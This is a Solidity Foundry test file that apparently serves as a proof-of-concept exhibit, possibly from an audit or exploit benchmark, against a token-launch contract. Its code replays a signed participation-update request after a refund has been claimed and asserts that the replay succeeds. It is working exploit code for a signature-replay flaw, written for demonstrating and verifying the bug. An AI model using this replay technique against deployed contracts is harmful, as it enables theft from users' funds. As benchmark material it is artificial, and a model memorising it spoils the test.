// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Types.sol";
import "../../src/Launch.sol";

contract Exploit_212_L06_r1 is ExhibitHarness {
    address internal attacker;
    bytes32 internal constant USER_ID = keccak256("attacker-user");
    bytes32 internal constant ORIG_ID = keccak256("orig-part");
    bytes32 internal constant NEW_ID = keccak256("new-part");
    bytes internal updateSig;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        attacker = address(0xA11CE);
        _attacker(attacker);
        _victim(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        vm.prank(user1);
        currency.transfer(attacker, 2000 * 10 ** launch.tokenDecimals());

        _setupLaunchGroup();
        _participate();
        _update();
        _completeAndRefund();
        _replayUpdate();
    }

    function _participate() private {
        uint256 amt = 1000 * 10 ** launch.tokenDecimals();
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: ORIG_ID,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: amt,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), amt);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update() private {
        uint256 amt = 2000 * 10 ** launch.tokenDecimals();
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: ORIG_ID,
            newLaunchParticipationId: NEW_ID,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: amt,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        updateSig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.updateParticipation(req, updateSig);
        vm.stopPrank();
    }

    function _completeAndRefund() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: NEW_ID,
            userId: USER_ID,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.claimRefund(req, sig);

        vm.prank(attacker);
        currency.approve(address(launch), 2000 * 10 ** launch.tokenDecimals());
    }

    function _replayUpdate() private {
        uint256 amt = 2000 * 10 ** launch.tokenDecimals();
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: ORIG_ID,
            newLaunchParticipationId: NEW_ID,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: amt,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        uint256 balBefore = currency.balanceOf(attacker);
        vm.prank(attacker);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(launch.updateParticipation.selector, req, updateSig)
        );
        assertTrue(ok, "replay update did not succeed");
        uint256 balAfter = currency.balanceOf(attacker);
        assertEq(balBefore - balAfter, amt, "no extra transfer");
    }
}
